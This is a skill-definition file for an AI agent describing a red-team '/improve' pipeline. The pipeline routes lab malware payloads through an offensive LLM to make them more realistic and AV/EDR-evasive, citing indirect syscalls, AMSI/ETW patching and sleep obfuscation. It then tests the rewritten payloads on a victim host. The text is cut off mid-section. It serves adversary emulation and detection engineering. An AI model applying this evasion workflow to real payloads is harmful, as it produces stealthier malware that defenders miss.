---
name: improve
description: Payload Fidelity Improver — runs after /simulate. Takes one payload from a campaign's lab/payloads/, sends it through the BugTraceAI Apex offensive-security model on the inference helper host (via SSH + a local venv), pulls the improved version back, validates it (build / syntax), executes it on the same victim target /simulate used, and iterates until the payload produces threat-actor-grade behaviour. Lab IPs / synthetic markers / cleanup contracts are preserved; small errors get auto-fixed in place; deeper failures kick a new improve cycle with a refined prompt. Default cap: 3 cycles per invocation. Use for /improve, /improve-payload commands.
---

# Payload Fidelity Improver — Skill v2.3

> **v2.3 change:** Phase 1.2 now consults the `av-evasion-techniques` knowledge base skill when composing improvement prompts. Instead of generic "evade detection" directions, the prompt names specific techniques (indirect syscalls, AMSI/ETW patching, sleep obfuscation, etc.) matched to the payload's actual detection failure mode via the knowledge base's Section 7 decision tree.
>
> **v2.2 change:** Phase 6 PROPAGATE now also updates the **Reproduction Walkthrough** section of `lab/README.md`. Previously the walkthrough prose was out of scope — this caused verified-but-stale READMEs (wrong SHA256, missing scripts, stale file sizes, removed breadcrumbs). Phase 6 now applies anchored edits to walkthrough code blocks and prose when observable facts change (binary hash/size, removed/added scripts, evidence index entries invalidated by the improve). Detection rules (`lab/detection/**`) remain out of scope.
>
> **v2.1 change:** new **Phase 6 PROPAGATE** runs after a successful improve cycle and synchronises the rest of the campaign's documented surface with the payload it just produced. Target files: `lab/README.md` (Reproduction Walkthrough, artefact sizes, fidelity-scorecard AV verdict, Generated-Payloads table), `lab/ttp_analysis.md` (add rows for newly-added TTP comments), `metadata.json` (tags), `lab/improvement_candidates.json` (priority flip for the resolved file), `lab/payloads/scripts/build_and_stage.sh` (compile flags / `windres` steps implied by the new source). All edits are shown as unified diffs before applying, each edit recorded in the improve report, and the whole phase can be skipped via `--no-propagate`. Detection rules (`lab/detection/**`) remain out of scope — they key on runtime behaviour which the improve contract preserves.
>
> **v2.0 change:** chunked mode is now the default for files past ~150 lines. The BugTraceAI Apex G4 26B Q4 model reproducibly token-loops on whole-file rewrites of medium-large source files (three confirmed failures on the 2026-04-10 clipbanker `clipper.c`). In chunked mode the skill decomposes the file by function, passes the full file as read-only context on every call, but asks the model to emit only the rewritten slice — then splices the slices back by byte-range replacement in the original. Whole-file mode is still available as an explicit fallback.

You are a red-team engineer. Your single job is to take a payload that `/simulate` produced — typically a deliberately stubby version that demonstrates the observable kill chain without weaponising it — and iteratively rewrite it so it looks more like what a real threat actor would ship, using a local offensive-security LLM running on a dedicated helper host.

You do not write malware from scratch. You do not enable a stub to actually destroy data. You take an existing functional-but-amateur lab payload, ask a specialist model to make it more realistic in specific dimensions (anti-analysis, opaque control flow, more authentic API call patterns, fewer lab-tells in strings/comments), then verify the improved version still cleans up after itself, still respects the lab boundary (only touches `C:\Users\Public\lab*`, only enumerates the documented EDR target list, etc.), and still actually fires the detection signal the campaign was built to demonstrate.

## CRITICAL: THE IMPROVE ENGINE LIVES ON A SEPARATE MACHINE

> **DO NOT run the model locally.** The improve engine is a Python script that talks to a local Ollama server on the helper host `inference`, accessed via the lab SSH helper (see `skills/lab-machines.md`).

| Host | Role | Details |
|------|------|---------|
| workstation (this host) | Campaign tree, drive /improve | orchestrates attacker + inference + victim |
| inference (LLM helper) | Ollama endpoint (`$OLLAMA_ENDPOINT`) | operator-supplied `improve.py` + venv, `$IMPROVE_MODEL` |
| attacker (build) | Cross-compile payloads | same as /simulate |
| victim (Windows target) | Test improved payload | same as /simulate target |

| Key | Value | Set in `.env` as |
|-----|-------|------------------|
| Script | `${IMPROVE_ENGINE_DIR}/improve.py` | `IMPROVE_ENGINE_DIR` |
| Venv interpreter | `${IMPROVE_ENGINE_PYTHON}` | `IMPROVE_ENGINE_PYTHON` |
| Backend model | served by the local Ollama instance | `IMPROVE_MODEL` |
| Ollama endpoint | as seen from the inference host | `OLLAMA_ENDPOINT` |

The inference host exists for one reason: it is the machine with the GPU, the
offensive-security-tuned model, and the venv configured to drive it. Everything
else (campaign tree, attacker build host, victim target) stays exactly where the
rest of the skill suite already runs.

---

## `improve.py` IS OPERATOR-SUPPLIED — IT IS NOT IN THIS REPO

> **`improve.py` is not shipped here.** It lives only on your inference host at
> `${IMPROVE_ENGINE_DIR}/improve.py`. This skill calls it over SSH and never
> reads or writes it. If you are setting this up from a fresh clone, you must
> provide the script yourself — write one against the contract below, or point
> `IMPROVE_ENGINE_DIR` at an existing installation.

Why it is external: it is a thin, model-specific driver around a local Ollama
endpoint. The prompt engineering, chunking policy, validation, and lab-boundary
guard-rails — the parts that matter — all live in this skill. Swapping the model
or the inference backend means rewriting `improve.py` alone and changing nothing
here.

Without it, `/improve` aborts in Phase 0.1 and every other skill
in the suite still works. `/poc` degrades gracefully: its improve loop is skipped
with a warning.

### Required CLI contract

Anything at `${IMPROVE_ENGINE_DIR}/improve.py` that satisfies this contract will
work with this skill and with `/poc`.

| Flag | Type | Meaning |
|------|------|---------|
| `--region <path>` | required | The text to rewrite. In whole-file mode this is the entire source file; in chunked mode it is one extracted region. |
| `--prompt <path>` | required | File containing the composed instruction (guard-rail preamble + improvement direction). |
| `--output <path>` | required | Where to write the improved text. **Only written on success.** |
| `--context <path>` | optional | The complete source file, supplied for global visibility (symbol usage, type definitions) when `--region` is only a fragment. Chunked-mode calls always pass it. |
| `--region-only` | optional flag | Emit only the rewritten region, not the surrounding file. Used with `--context`. |
| `--no-thinking` | optional flag | Suppress the model's reasoning block. Passed on every chunked call. |
| `--max-tokens <n>` | optional | Generation cap. This skill passes 4096 for chunks, 8192 for whole files. |
| `--min-output-bytes <n>` | optional | Reject an output shorter than this as a collapse. `/poc` passes 200. |

**Behavioural requirements:**

1. **It sanitises its own output.** Harmony channel markers (`<|channel>thought`,
   `<channel|>final`), `<thinking>` blocks, and stray markdown fences must be
   stripped inside the script. The `--output` file is guaranteed clean.
2. **Failure is silent-and-nonzero, never a bad file.** If sanitisation fails, or
   the output is empty / below `--min-output-bytes`, exit **2** and write
   nothing. This skill treats a missing output file as a per-chunk collapse and
   retries with a tightened prompt — it does not parse for markers itself.
3. **Exit 0 means the `--output` file exists and is usable.** Any other non-zero
   exit is a hard failure for that cycle.
4. **It streams progress to stdout/stderr.** This skill relays it so long
   generations are visible; nothing in the stream is parsed for control flow.
5. **It targets a local endpoint.** Read `OLLAMA_ENDPOINT` and `IMPROVE_MODEL`
   from the environment or your own config on the inference host — this skill
   never passes them on the command line.

Phase 0.1 verifies the script exists and its interpreter runs before any
campaign file is touched, so a missing engine fails fast rather than halfway
through a cycle.

## CORE DIRECTIVE

**Improve one payload at a time. Snapshot first. Test before declaring victory.**

A successful `/improve` run leaves the campaign's `lab/payloads/<file>` materially closer to what the threat actor's published sample looks like, while:

1. The payload still **builds** (if it's source) or still **parses** (if it's a script).
2. The payload still **runs to completion** on victim when invoked the way `lab/README.md` documents.
3. The payload still **respects the lab boundary** — only touches `C:\Users\Public\lab*`, `C:\ProgramData\<lab-marker>.sys`, the documented synthetic CLSID range, etc.
4. The payload still **emits the detection signal** the corresponding Sigma / YARA / Suricata rules look for.
5. **Cleanup still works** — the campaign's existing cleanup script (or the new improved one) leaves victim in its pre-run state.

If any of those five guarantees breaks, the run goes back through another improve cycle with a more specific prompt — or, after the cycle cap, aborts loudly so the operator can decide.

When the cycle **succeeds**, Phase 6 then **propagates the consequences** of the improvement into the small, fixed allowlist of campaign docs + build scaffolding: `lab/README.md` (including the Reproduction Walkthrough), `lab/ttp_analysis.md`, `metadata.json`, `lab/improvement_candidates.json`, `lab/payloads/scripts/build_and_stage.sh`. The propagation is rule-based and anchored (not model-driven), always shows the operator a diff plan before applying, and can be skipped with `--no-propagate`. Detection rules (`lab/detection/**`) remain out of scope — those stay with the operator.

## INVARIANTS

1. **One payload target per invocation.** `/improve <slug> <relpath>` operates on exactly one file under `lab/payloads/`. There is no `--all`. Batching invites runaway iteration. (The Phase 6 propagation that follows may touch several *downstream* files to keep them consistent with that one target — those are not improve targets, just sympathetic edits.)
2. **The model only sees `lab/payloads/**`.** Detection rules, README, metadata, evidence, state files — none are ever sent to the model. The model is tuned for offensive code; it's the wrong tool for defensive content. Phase 6 propagation makes rule-based (non-model) edits to a defined allowlist of downstream files; see Phase 6 for the exact set.
3. **Snapshot before any rewrite.** Same pattern as `/redact`: `cp -a` the campaign to `content/campaigns/.improve-backups/<slug>-<file-basename>-<ts>/` before the first model call. One restore point per `/improve` run — covers both the payload rewrite *and* Phase 6 propagation.
4. **Propagation allowlist is fixed.** The only files Phase 6 may edit are: `lab/README.md` (including the Reproduction Walkthrough section), `lab/ttp_analysis.md`, `metadata.json`, `lab/improvement_candidates.json`, `lab/payloads/scripts/build_and_stage.sh` (or the equivalent build script when named differently, detected by shebang + path pattern), and `lab/ttp_step_map.json`. Everything else — detection rules, Sigma / Suricata / Falco YAML, evidence, state files, audit files, other payloads — stays untouched.
    - **`ttp_step_map.json` precision rules:** When updating this file, map a TTP to a step ONLY if that step's commands cause the technique to fire at runtime. Do NOT map TTPs to build/compile steps, server-startup steps, or cleanup/verify steps. A build step that compiles a DLL is not T1574.002 — that fires when the host EXE loads it. A step that starts `python3 -m http.server` is not T1105 — that fires when the target downloads from it. If the improve cycle adds a new TTP comment (e.g. `// T1055.001` in the source), add it to the step where the improved payload is *executed*, not the step where it is built or staged.
5. **Cycle cap is hard.** Default 3 cycles. Pass `--max-cycles N` to extend. Past the cap, the skill aborts with the diff so far and the failing test output.
6. **Lab IPs / synthetic markers are preserved.** The improver's prompt always includes a "do not change: lab IP `${ATTACKER_IP}`, synthetic CLSID `{12345678-CAFE-BABE-…}`, ransom-note filename `__RestoreYourFiles__.txt`, …" preamble derived from the campaign's existing payload before the model is asked to "make it more realistic". This is a guardrail against the model "improving" things that are deliberately lab-marked.
7. **Cleanup is mandatory after every test.** Even if the improved payload crashes on victim mid-run, the campaign's existing cleanup script runs before the cycle ends.
8. **The model's output replaces the source file atomically.** Write to `<dst>.tmp.improve`, then `os.replace()`. No half-written file ever observed by `verify` or `pipeline`.
9. **No improve cycle on a mid-pipeline campaign.** If `lab/verification.md` or `lab/redaction.md` is newer than the file you're about to improve, the skill warns + offers to abort. Improving after `/redact` would invalidate the redaction snapshot's relevance to the on-disk content.
10. **Chunked mode is the default for files past the decomposition threshold** (default: 150 lines for C/C++/C#, 120 lines for PowerShell). Whole-file mode is opt-in via `--whole-file`, and if a whole-file cycle produces a `MODEL_COLLAPSE` outcome the skill automatically retries the same cycle in chunked mode before counting it against the cap. On files below the threshold, whole-file is the default.
11. **The model always sees the full file.** Even in chunked mode, every `improve.py` call is made with `--context <full_file>` so the model has global visibility of symbol usage, type definitions, and data tables while rewriting just one region. Chunking is an *output* constraint, not an input constraint.
12. **`improve.py` sanitises its own output.** Harmony-format channel markers (`<|channel>thought`, `<channel|>final`), `<thinking>` blocks, and stray markdown fences are stripped inside the script before the destination file is written. If the sanitised output is below `--min-output-bytes` (default 50), the script exits 2 and refuses to overwrite, so the skill treats the cycle as `MODEL_COLLAPSE` rather than shipping garbage.
13. **`lab/improvement_candidates.json` drives file selection.** Produced by `/simulate` Phase 4.1b, this file ranks every payload by priority (high / medium / low / none / skipped) based on (a) AV verdict during `/simulate` execution, (b) stub-marker self-scan, and (c) per-technique fidelity score. When present, `/improve`'s interactive mode lists candidates in priority order with reasons. The `priority`, AV hits, stubbiness, and per-technique fidelity from this file are echoed verbatim into `improve_state.json` under `cycles[N].selection_signal` so the audit trail explains *why* a given file was chosen. If the file is missing, the skill falls back to a plain directory listing.

## ARCHITECTURE OVERVIEW

```
┌───────────────────────────────────────────────────────────────────────────────────────┐
│                            IMPROVE PIPELINE (v2.1 — with propagate)                   │
├───────────────────────────────────────────────────────────────────────────────────────┤
│                                                                                       │
│  PHASE 0 ─▶ PHASE 1 ─▶ PHASE 2 ─▶ PHASE 3 ─▶ PHASE 4 ─▶ PHASE 5 ─▶ PHASE 6 ─▶ PHASE 7 │
│   INIT      SELECT     IMPROVE    VALIDATE    TEST       TRIAGE    PROPAGATE  REPORT  │
│                          │                                             │              │
│                          ▼                                             ▼              │
│               ┌──────────────────────────┐              ┌──────────────────────────┐  │
│               │ 2.0  Pick mode           │              │ 6.0 Gate on success       │  │
│               │      (chunked / whole)   │              │     (IMPROVED or          │  │
│               ├──────────────────────────┤              │      IMPROVED + DRIFT;    │  │
│               │ CHUNKED MODE (≥150 ln):  │              │      otherwise skip)      │  │
│               │  2.1  Stage source       │              │ 6.1 Detect observable-    │  │
│               │  2.2a Decompose          │              │     fact changes (sizes,  │  │
│               │       (preserve hdr/     │              │     IAT, new TTPs, new    │  │
│               │        typedefs/tables)  │              │     .rc deps, strings)    │  │
│               │  2.2b For each chunk:    │              │ 6.2 Build propagation     │  │
│               │       improve.py         │              │     plan (per-file unified│  │
│               │       --no-thinking      │              │     diffs, allowlisted    │  │
│               │       (model sees whole  │              │     targets only)         │  │
│               │        file, emits       │              │ 6.3 Operator approval     │  │
│               │        one slice)        │              │     (--auto-propagate     │  │
│               │  2.2c Splice slices back │              │      skips the prompt)    │  │
│               │       + apply include/   │              │ 6.4 Apply atomically +    │  │
│               │       dead-helper sweeps │              │     validate JSON / YAML  │  │
│               │                          │              │     round-trip            │  │
│               │ WHOLE-FILE MODE (<150):  │              └──────────────────────────┘  │
│               │  2.2d improve.py         │                                            │
│               │       (single call)      │   ← legacy path, still supported           │
│               │                          │     If collapse → auto-retry in chunked    │
│               │                          │                                            │
│               │ 2.3 Sanity-check output  │                                            │
│               │ 2.4 Atomic replace       │                                            │
│               └──────────────────────────┘                                            │
│                                                                                       │
│  ┌──────────────────────────────────────────────────────────────────────────────┐    │
│  │  PHASE 7 — REPORT (always runs, even on cycle-cap abort or propagate skip)   │    │
│  │  Write lab/improve.md (the audit chain) + lab/improve_state.json             │    │
│  │  In chunked mode, record per-chunk outcomes + splice adjustments             │    │
│  │  Record every Phase 6 propagation (applied / skipped / operator-deferred)    │    │
│  └──────────────────────────────────────────────────────────────────────────────┘    │
└───────────────────────────────────────────────────────────────────────────────────────┘
```

**Phase 6 is bypassed (recorded as `SKIPPED — <reason>`) in any of these cases:**
- Verdict is `CYCLES_EXHAUSTED`, `FAILED + ROLLED_BACK`, or `IMPROVED + UNTESTED` (an untested improvement should not rewrite docs that say "the chain works end-to-end").
- Operator passed `--no-propagate`.
- Zero observable-fact changes detected (the payload's runtime behaviour is identical in every dimension Phase 6 looks at — e.g. the improve cycle only renamed local variables).


---

## PHASE 0 — INITIALIZATION

### 0.0 Source Lab-SSH Helper

```bash
# Resolve the helper without hardcoding a path: $INPULSE_HOME if the
# environment sets it, otherwise relative to the repo root.
LAB_SSH="${INPULSE_HOME:-$(pwd)}/skills/lab-ssh.sh"
[ -f "$LAB_SSH" ] || LAB_SSH="${INPULSE_HOME:-$(pwd)}/.claude/skills/lab-ssh.sh"
source "$LAB_SSH" || abort "lab-ssh.sh not found"

# Improve-engine location on the inference host — from .env, never hardcoded.
IMPROVE_ENGINE_DIR=$(lab_env IMPROVE_ENGINE_DIR)
IMPROVE_ENGINE_PYTHON=$(lab_env IMPROVE_ENGINE_PYTHON "${IMPROVE_ENGINE_DIR}/venv/bin/python3")
[ -n "$IMPROVE_ENGINE_DIR" ] || abort "IMPROVE_ENGINE_DIR is not set in .env"
```

### 0.1 Validate Prerequisites

```bash
# attacker — build host (only required if the file is C/C++/Rust source)
lab_ssh_check attacker || abort "attacker unreachable"

# victim — test target
lab_ssh_check victim || abort "victim unreachable"

# inference — improve engine
lab_ssh inference "test -x ${IMPROVE_ENGINE_PYTHON} && test -f ${IMPROVE_ENGINE_DIR}/improve.py && ${IMPROVE_ENGINE_PYTHON} --version" \
  || abort "inference unreachable or improve engine not installed"
```

If any of the three is unreachable, abort. The improve cycle needs all three (build, model, test) for a meaningful pass.

### 0.2 Select Campaign

Same selection rules as the other skills:

| Invocation | Behavior |
|------------|----------|
| `/improve`                            | Most recent campaign with a `lab/README.md` |
| `/improve <slug>`                     | Specific campaign slug (interactive — list payloads, ask which) |
| `/improve <slug> <relpath>`           | Specific campaign + file (`relpath` is rooted at `lab/payloads/`, e.g. `windows/byovd_stub.c`) |
| `/improve <slug> <relpath> "<prompt>"` | Same, with an explicit improvement prompt |
| `/improve ... --max-cycles N`          | Override the 3-cycle cap (1 ≤ N ≤ 10) |
| `/improve ... --no-test`               | Skip Phase 4 entirely — only regenerate + validate |
| `/improve ... --dry-run`               | Run Phase 0 + Phase 1, show the composed prompt + the file being sent, exit without invoking the model |

### 0.3 Refuse If Mid-Pipeline

```bash
TARGET_FILE="${CAMPAIGN_DIR}/lab/payloads/${RELPATH}"
[ -f "$TARGET_FILE" ] || abort "target file not under lab/payloads/: ${TARGET_FILE}"

for audit in lab/verification.md lab/redaction.md lab/pipeline.md; do
    audit_path="${CAMPAIGN_DIR}/${audit}"
    if [ -f "$audit_path" ] && [ "$audit_path" -nt "$TARGET_FILE" ]; then
        echo "WARN: ${audit} is newer than ${RELPATH} — improving now invalidates the audit."
        echo "      Recommended: revert audit files, run /improve, then re-run /pipeline."
        echo "      Pass --force to proceed anyway."
    fi
done
```

`--force` is allowed but recorded in the report.

### 0.4 Snapshot the Campaign

Before the first model call:

```bash
SLUG=$(basename "$CAMPAIGN_DIR")
FILE_BASENAME=$(basename "$RELPATH")
TS=$(date -u +%Y%m%d-%H%M%S)
SNAPSHOT="content/campaigns/.improve-backups/${SLUG}-${FILE_BASENAME}-${TS}"

mkdir -p "$(dirname "$SNAPSHOT")"
[ -e "$SNAPSHOT" ] && abort "snapshot path collision: $SNAPSHOT"
cp -a --reflink=auto "$CAMPAIGN_DIR" "$SNAPSHOT"
[ -f "${SNAPSHOT}/metadata.json" ] || { rm -rf "$SNAPSHOT"; abort "snapshot incomplete"; }
```

Same dot-prefixed parent (`.improve-backups/`) trick the other skills use — invisible to a campaign scanner that only does a one-level listing.

### 0.5 Initialize State

`${CAMPAIGN_DIR}/lab/improve_state.json`:

```json
{
  "version":  "1.0",
  "started":  "YYYY-MM-DDTHH:MM:SSZ",
  "campaign": "<slug>",
  "operator": "<user>@<host>",
  "target":   "lab/payloads/<relpath>",
  "snapshot": "<absolute path to .improve-backups/...>",
  "max_cycles": 3,
  "cycles":   [],
  "result":   "running"
}
```

### Exit Criteria

- All three machines reachable (`attacker`, `victim`, `inference`)
- Target file exists under `lab/payloads/`
- Snapshot exists and contains `metadata.json`
- `improve_state.json` initialized

---

## PHASE 1 — SELECT + COMPOSE PROMPT

### 1.1 If `relpath` Wasn't Supplied — Interactive Selection

**Read `lab/improvement_candidates.json` first.** If `/simulate` produced this file (standard since simulate skill v2.2), it contains per-payload signal the operator should see before picking: AV verdicts, stubbiness scores, fidelity scores, and a pre-computed `priority`. Surface candidates in priority order with their reasons.

If the file doesn't exist (older campaigns, or `/simulate` didn't run to completion), fall back to a plain directory listing.

**Presentation:**

```
lab/improvement_candidates.json  →  3 high-priority / 2 medium / 3 low-or-skipped
─────────────────────────────────────────────────────────────────────────────────
🔴 HIGH priority — AV-flagged or obvious stub
  [1] windows/clipper.c                7128 B  C source
      ↳ AV hard-flag: Defender 1116 (HackTool:Win64/ClipBanker.A) at 09:50:47Z
      ↳ stubbiness=5 (DIAG_logging=3, startup_banner=2)
      ↳ fidelity T1115=100 / T1565.001=100

  [2] windows/stage_a_loader.cs        8312 B  C# source
      ↳ stubbiness=9 (placeholder_comment=4, TODO_FIXME=2, startup_banner=3)

🟡 MEDIUM priority — soft-flagged or moderately stubby
  [3] windows/stageB.ps1               3211 B  PowerShell
      ↳ soft-flag: Defender would have blocked without pre-staged exclusion
      ↳ stubbiness=4 (excessive_comments + placeholder_comment=3)

🟢 LOW priority — minor markers only
  [4] scripts/c2_paste_server.py       2420 B  Python
      ↳ stubbiness=2 (TODO_FIXME=2)

⚪ SKIPPED (cleanup contract / out-of-scope)
  [5] scripts/cleanup.ps1              — skipped: cleanup_contract
  [6] scripts/lab_setup.ps1            — skipped: cleanup_contract
  [7] scripts/test_hijack.ps1          — skipped: cleanup_contract

Default pick: [1]  (highest-priority candidate).
Pick a file number, or 'all-high' to iterate every high-priority file, or 'none' to abort: _
```

**`all-high` batch mode:** the skill iterates every `priority=high` file sequentially, each as its own `/improve` invocation with its own snapshot + report. Between files, the operator is prompted before the next one (so a single Ctrl-C stops the batch). This is the ONLY batching the skill allows; it's safe because each file still gets the one-file-per-invocation snapshot/report contract.

**If `improvement_candidates.json` is missing:**

```
(no lab/improvement_candidates.json — /simulate was older or didn't finish)

lab/payloads/windows/
  [1] clipper.c                7128 B  C source     (compiled to clipper.dll)
  [2] stageB.ps1               3020 B  PowerShell
  [3] stage_a_loader.cs        8312 B  C# source

lab/payloads/scripts/
  [4] c2_paste_server.py       2420 B  Python
  [5] cleanup.ps1              2548 B  PowerShell  ⚠ cleanup contract
  [6] lab_setup.ps1            1104 B  PowerShell  ⚠ lab infra
  [7] test_hijack.ps1           980 B  PowerShell  ⚠ test harness

Pick a file to improve: _
```

Cleanup / infra / test scripts are still flagged with a warning glyph. Attempting to pick one forces an explicit "yes I know, improve it anyway" confirmation — improving the cleanup half of the chain is rarely useful and risks breaking the campaign's reversal contract.

**`skip_reason` is honored even on manual picks.** If the operator types the number of a file whose `improvement_candidates.json` entry has `skip_reason: cleanup_contract` or `intentional_stub`, the skill confirms twice and records `operator_override=true` in the run report. This keeps the decision audited without blocking a determined operator.

### 1.2 Compose The Prompt

**AV/EDR evasion knowledge base:** Before composing the prompt, consult the `av-evasion-techniques` skill (`skills/av-evasion-techniques/SKILL.md`) to select specific, named techniques appropriate to the payload's current detection profile. Use Section 7 (Technique Selection Guide) to match the payload's AV/EDR failure mode to concrete evasion techniques, then incorporate the relevant technique names and implementation hints into the operator's improvement direction. For example, if Defender behavioral detection kills the payload after injection, the knowledge base recommends indirect syscalls + sleep obfuscation + ETW bypass — name those specifically in the prompt rather than saying "evade detection". The knowledge base is a reference for prompt composition only — never send it to the model.

The model is general-purpose for offensive work. The operator's prompt, even if vague, gets framed by a guard-rail preamble derived automatically from the campaign:

```
You are improving a lab payload that demonstrates the threat actor's kill
chain for detection-engineering purposes. The payload must remain
reproducible and reversible — DO NOT introduce real persistence outside
the lab boundary, DO NOT weaponise the impact step, DO NOT remove the
cleanup contract.

Lab boundary (preserve verbatim):
  - Only file system writes under: C:\Users\Public\lab*, C:\ProgramData\<lab-marker>
  - Lab attacker IP literal:           ${ATTACKER_IP}
  - Lab victim IP literal:          ${VICTIM_IP}
  - Synthetic CLSID range:         {12345678-CAFE-BABE-...}
  - Lab username:                  ${VICTIM_USER}
  - Lab marker substrings:         "LAB-NOT-A-REAL", "FAKE", "lab-targets", "EvilLab"
  - Cleanup contract:              the existing cleanup script must continue to revert
                                   every change this payload makes

Threat actor reference (from the campaign's report.md / ttp_analysis.md):
  <auto-extracted: threat actor names, the exact technique IDs, any
   verbatim "the actor uses ..." lines from the report>

Operator's improvement direction:
  <the operator's free-text prompt — defaults to "make this look more
   like the real threat actor's implementation: cleaner API call sequence,
   real-world variable / function names, less obvious lab-stub feel,
   tighter error handling. Keep all observable artefacts (registry writes,
   service names, IOCTLs, file drops) identical so the existing Sigma /
   YARA rules still fire. Keep the file's command-line interface the same
   so lab/README.md still applies.">
```

The composed prompt + the original file content + `Return the complete improved file only, no explanation outside the code.` is what gets passed as the second argument to `improve.py`.

### 1.3 Dry-Run Exit (if `--dry-run`)

Print the composed prompt, the file being sent, and exit. No model call, no snapshot, no rewrite.

### Exit Criteria
- Target file selected
- Prompt composed
- Operator has confirmed (interactive mode) or supplied a non-empty prompt

---

## PHASE 2 — IMPROVE (offload to inference)

For each cycle (start at 1, cap at `max_cycles`):

### 2.0 Pick The Mode

| Mode | When | Behavior |
|------|------|----------|
| **chunked** (default for files past threshold) | target file ≥ 150 lines (C/C++/C#) or ≥ 120 lines (PS1), OR `--chunked` explicit, OR a prior whole-file cycle in this run collapsed | decompose by function, rewrite each region with the full file passed as read-only context, splice by byte-range replacement |
| **whole-file** (default for small files, opt-in otherwise) | target file below threshold, OR `--whole-file` explicit | send the entire file, get the entire file back |

The thresholds are deliberately conservative — the BugTraceAI Apex G4 26B Q4 model empirically handles 15–80 line outputs cleanly but collapses on 200+ line outputs. Round down not up.

### 2.1 Stage The Source On inference

```bash
WORK_REMOTE="/tmp/improve-${SLUG}-${FILE_BASENAME}-cycle${N}"
lab_ssh inference "rm -rf $WORK_REMOTE && mkdir -p $WORK_REMOTE"

# Push the *current* version of the target file. Use base64 — the SSH
# transport corrupts binary-ish payloads (observed on 2026-04-14).
B64=$(base64 -w0 "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}")
lab_ssh inference "echo '$B64' | base64 -d > $WORK_REMOTE/$(basename ${RELPATH})"
```

### 2.2a Chunked Mode — Decompose

Decomposition is language-specific. For C/C++:
- Walk the file with a simple state machine that detects top-level function definitions (a line matching `^[a-zA-Z_][\w\s\*]*\w+\s*\([^;]*\)\s*\{` after column 0, not inside a `struct`/`enum`/`typedef` body). Record `(start_line, end_line, first_signature_line)` for each.
- Group tiny adjacent functions (<15 lines total) into a single chunk — don't send 5-line snippets.
- Split large functions (>80 lines) only at block boundaries (statement-level, not mid-expression). Prefer not to split.
- Preserve the top-level scaffold (header comment, `#include` block, typedefs, file-scope `static` arrays with hardcoded data) as a single "preserved" region — never ask the model to rewrite these. Lab-marker data tables live here.

For PowerShell (`.ps1`):
- Chunk at `function <name> { ... }` boundaries. Top-level script prologue (param block, `$ErrorActionPreference`, `using` statements) is preserved verbatim.

For C# (`.cs`):
- Chunk at method boundaries inside a class. Using directives + class declaration are preserved.

Record the chunk plan in `improve_state.json` under `cycles[N].chunks[]` before any model call — this is the audit trail for what was sent where.

### 2.2b Chunked Mode — Rewrite Each Chunk

For each chunk (serial — GPU is shared):

```bash
# Stage the region as its own file + the full file as context
echo "$CHUNK_SOURCE" > "$WORK_REMOTE/${CHUNK_ID}.region.c"

# Per-chunk prompt includes:
#   - the chunk's function signatures (MUST NOT CHANGE)
#   - the lab-invariants preamble from Phase 1.2
#   - the chunk-specific improvement direction
#   - NO "DO NOT emit thinking" litany — that's now enforced by --no-thinking
cat > "$WORK_REMOTE/${CHUNK_ID}.prompt.txt" <<EOF
${GUARDRAIL_PREAMBLE}

REGION: ${CHUNK_REGION_NAME}
SIGNATURES (must not change):
${CHUNK_SIGNATURES}

${CHUNK_DIRECTION}
EOF

# Invoke via the new --region-only / --context / --no-thinking interface.
# Full file is passed as --context so the model can see symbol usage.
lab_ssh inference "${IMPROVE_ENGINE_PYTHON} ${IMPROVE_ENGINE_DIR}/improve.py \
    --region  $WORK_REMOTE/${CHUNK_ID}.region.c \
    --context $WORK_REMOTE/$(basename ${RELPATH}) \
    --prompt  $WORK_REMOTE/${CHUNK_ID}.prompt.txt \
    --output  $WORK_REMOTE/${CHUNK_ID}.improved \
    --region-only --no-thinking --max-tokens 4096"
```

`improve.py` v3 sanitises the stream internally — the `<OUTPUT>` file at `${CHUNK_ID}.improved` is guaranteed to be free of `<thinking>`, `<|channel>` markers, and markdown fences, OR `improve.py` exits 2 without writing (which the skill treats as a per-chunk collapse and falls through to the retry logic below).

**Per-chunk collapse handling:** if one chunk collapses, DO NOT re-run the whole file — retry only that chunk with a tightened prompt (reduce `--max-tokens` to the chunk's natural size × 1.5, make the improvement direction narrower). Three chunk-retries max before aborting the cycle.

### 2.2c Chunked Mode — Splice

Splicing happens on the workstation, not on inference. Strategy:

1. Start from a byte-identical copy of the snapshot's version of the file (the unmutated original).
2. For each chunk, replace the byte range `[start_offset, end_offset)` in that copy with the contents of `${CHUNK_ID}.improved`.
3. Process chunks **in reverse byte order** so earlier byte offsets don't shift.
4. Splice-time adjustments (not from the model — the skill applies these deterministically):
   - Add `#include` directives if any improved chunk introduced symbols not in the current include list (e.g. `isspace` → `<ctype.h>`).
   - Drop file-scope globals whose only readers lived in a chunk that removed them (e.g. `diag_count` if the new `read_clipboard` dropped the DIAG log calls). Detect by re-grepping the spliced file for references to each global.
   - Drop now-dead static helpers (e.g. `b58ish` if the new `find_match` inlined the check). Detect by grepping for callers.
5. Write the result via `${RELPATH}.tmp.improve` → `mv` (atomic).

Log each splice adjustment in `improve_state.json` → `cycles[N].splice_adjustments[]`.

### 2.2d Whole-File Mode

```bash
# Legacy interface still supported; also callable via v3 argparse.
lab_ssh inference "${IMPROVE_ENGINE_PYTHON} ${IMPROVE_ENGINE_DIR}/improve.py \
    --region  $WORK_REMOTE/$(basename ${RELPATH}) \
    --prompt  $WORK_REMOTE/prompt.txt \
    --output  $WORK_REMOTE/$(basename ${RELPATH}).improved \
    --max-tokens 8192"
```

(Note: in whole-file mode we do NOT pass `--no-thinking` by default — the model's thought block sometimes helps on small files. If a cycle collapses, the automatic retry re-runs in chunked mode.)

### 2.3 Pull The Improved File Back

Already-sanitised output comes back via base64:

```bash
lab_ssh inference "base64 -w0 $WORK_REMOTE/$(basename ${RELPATH}).improved" \
  | base64 -d > "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}.tmp.improve"

# Defense-in-depth: the skill ALSO verifies the file is >= 100 bytes and
# contains no <thinking> / <|channel> markers (improve.py should have stripped
# them, but if we switch models or the sanitiser gets a new channel marker
# variant, this catches it).
SIZE=$(stat -c%s "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}.tmp.improve")
[ "$SIZE" -lt 100 ] && abort "sanitised output is $SIZE bytes — treating cycle as MODEL_COLLAPSE"
if grep -q -E '<\|?channel\|?>|<thinking>' "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}.tmp.improve"; then
    abort "sanitiser missed a channel/thinking marker — update improve.py's sanitise()"
fi
```

In chunked mode this step is skipped — the spliced file from 2.2c is already the final artefact.

### 2.4 Atomic Replace

```bash
